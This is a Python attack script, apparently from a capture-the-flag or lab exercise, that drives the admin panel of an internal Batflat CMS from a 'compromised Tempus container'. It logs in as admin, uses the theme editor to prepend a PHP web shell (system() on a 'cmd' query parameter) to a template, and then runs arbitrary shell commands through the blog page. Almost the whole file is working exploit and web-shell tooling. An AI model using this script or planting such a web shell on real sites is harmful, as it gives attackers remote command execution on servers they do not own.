#!/usr/bin/env python3
"""Inspect an internal Batflat CMS from the compromised Tempus container."""
import argparse
import html
import http.cookiejar
import os
import re
import urllib.parse
import urllib.request


BASE = "http://newcms.mofo.pwn"
JAR = "/tmp/tempus-cms.cookies"


def request(path, data=None):
    jar = http.cookiejar.MozillaCookieJar(JAR)
    if os.path.exists(JAR):
        jar.load(ignore_discard=True, ignore_expires=True)
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(jar))
    payload = urllib.parse.urlencode(data).encode() if data is not None else None
    with opener.open(BASE + path, data=payload, timeout=12) as response:
        text = response.read().decode("utf-8", "replace")
        print("HTTP", response.status, response.url)
    jar.save(ignore_discard=True, ignore_expires=True)
    return text


def summarize(text):
    for pattern in [r"<title[^>]*>(.*?)</title>", r"<form[^>]*>",
                    r"<input[^>]*>", r"<textarea[^>]*>",
                    r"<option[^>]*>[^<]*</option>",
                    r"<a[^>]*href=[\"'][^\"']+[\"'][^>]*>"]:
        for item in re.findall(pattern, text, re.I | re.S):
            item = re.sub(r"\s+", " ", item).strip()
            print(item[:300])


def main():
    p = argparse.ArgumentParser()
    p.add_argument("action", choices=["get", "login", "post", "inject", "shell"])
    p.add_argument("path", nargs="?", default="/admin/")
    p.add_argument("fields", nargs="*")
    args = p.parse_args()
    data = None
    if args.action == "login":
        password = os.environ["CMS_PASS"]
        data = {"username": "admin", "password": password, "login": "1"}
    elif args.action == "post":
        data = dict(x.split("=", 1) for x in args.fields)
    elif args.action == "inject":
        previous = request(args.path)
        match = re.search(r'<textarea[^>]+name="content"[^>]*>(.*?)</textarea>', previous, re.I | re.S)
        if not match:
            raise RuntimeError("Theme editor textarea not found")
        content = html.unescape(match.group(1))
        payload = '<?php if (isset($_GET["cmd"])) { system($_GET["cmd"]); } ?>\n'
        data = {"t": urllib.parse.parse_qs(urllib.parse.urlsplit(args.path).query)["t"][0],
                "content": payload + content, "save": "Save"}
    elif args.action == "shell":
        text = request("/blog?cmd=" + urllib.parse.quote(args.path, safe=""))
        print(text.split("<!DOCTYPE html>", 1)[0].strip())
        return
    text = request(args.path, data)
    summarize(text)


if __name__ == "__main__":
    main()
